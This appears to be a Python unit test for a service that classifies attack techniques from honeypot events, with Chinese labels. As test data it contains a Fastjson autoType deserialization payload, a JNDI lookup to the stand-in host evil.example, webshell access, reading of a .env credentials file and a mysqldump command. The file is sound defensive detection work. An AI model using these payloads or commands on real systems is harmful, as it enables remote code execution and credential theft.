"""攻击手段识别与原理测试。"""
from __future__ import annotations

import unittest
from types import SimpleNamespace

from app.services.attack_techniques import identify


def ev(i, *, stage="", event_type="", eventid="", command="", raw=""):
    return SimpleNamespace(
        id=i, stage=stage, event_type=event_type, eventid=eventid,
        command=command, raw=raw, ts=None, src_ip="203.0.113.50",
        username="root", severity=45, session_key="s1",
    )


class TestAttackTechniques(unittest.TestCase):
    def test_fastjson(self):
        events = [
            ev(1, stage="initial_access", event_type="exploit_attempt",
               eventid="http.fastjson.autotype", raw='{"@type":"com.sun.rowset.JdbcRowSetImpl"}'),
            ev(2, stage="execution", event_type="exploit_attempt",
               eventid="http.fastjson.jndi", command="ldap://evil.example/x"),
            ev(3, stage="execution", event_type="webshell_access", eventid="http.webshell",
               command="cat /shell.jsp"),
        ]
        out = identify(events, {"stage_counts": {"initial_access": 1, "execution": 2}})
        self.assertIn("Fastjson", out["attack_method"])
        self.assertIn("反序列化", out["attack_method_principle"])
        self.assertIn("autoType", out["attack_method_principle"])
        codes = [t["code"] for t in out["attack_techniques"]]
        self.assertIn("fastjson", codes)
        self.assertIn("webshell", codes)
        self.assertEqual(out["attack_techniques"][0]["code"], "fastjson")

    def test_ssh_brute_and_chain(self):
        events = [
            ev(1, stage="brute_force", event_type="auth_failure", eventid="cowrie.login.failed"),
            ev(2, stage="brute_force", event_type="auth_failure", eventid="cowrie.login.failed"),
            ev(3, stage="initial_access", event_type="auth_success",
               eventid="cowrie.login.success", command="ssh root@172.20.0.3"),
            ev(4, stage="credential_access", event_type="command",
               eventid="cowrie.command.input", command="cat /app/.env"),
            ev(5, stage="collection", event_type="command",
               eventid="cowrie.command.input", command="mysqldump -u root hr x"),
        ]
        out = identify(events, {"stage_counts": {
            "brute_force": 2, "initial_access": 1, "credential_access": 1, "collection": 1,
        }})
        self.assertIn("SSH 口令爆破", out["attack_method"])
        self.assertIn("登录", out["attack_method"])
        self.assertIn("弱口令", out["attack_method_principle"])
        codes = [t["code"] for t in out["attack_techniques"]]
        self.assertIn("ssh_bruteforce", codes)
        self.assertIn("credential_access", codes)
        self.assertIn("data_collection", codes)
        fast = next(t for t in out["attack_techniques"] if t["code"] == "credential_access")
        self.assertIn(".env", fast["principle"])
        self.assertTrue(fast["evidence_ids"])

    def test_ssh_login_primary(self):
        events = [
            ev(1, stage="initial_access", event_type="auth_success", command="ssh root@172.20.0.3"),
            ev(2, stage="credential_access", event_type="command", command="cat /app/.env"),
        ]
        out = identify(events, {"stage_counts": {"initial_access": 1, "credential_access": 1}})
        self.assertIn("SSH", out["attack_method"])
        self.assertIn("有效账户", out["attack_method"])
        self.assertIn("登录", out["attack_method_principle"])
        self.assertIn("credential_access", [t["code"] for t in out["attack_techniques"]])

    def test_no_attack(self):
        events = [ev(1, stage="session", event_type="session_start", eventid="cowrie.session.connect")]
        out = identify(events, {"stage_counts": {"session": 1}})
        self.assertEqual(out["attack_method"], "未识别到明确攻击手段")
        self.assertTrue(out["attack_method_principle"])
        self.assertEqual(out["attack_techniques"], [])


if __name__ == "__main__":
    unittest.main()
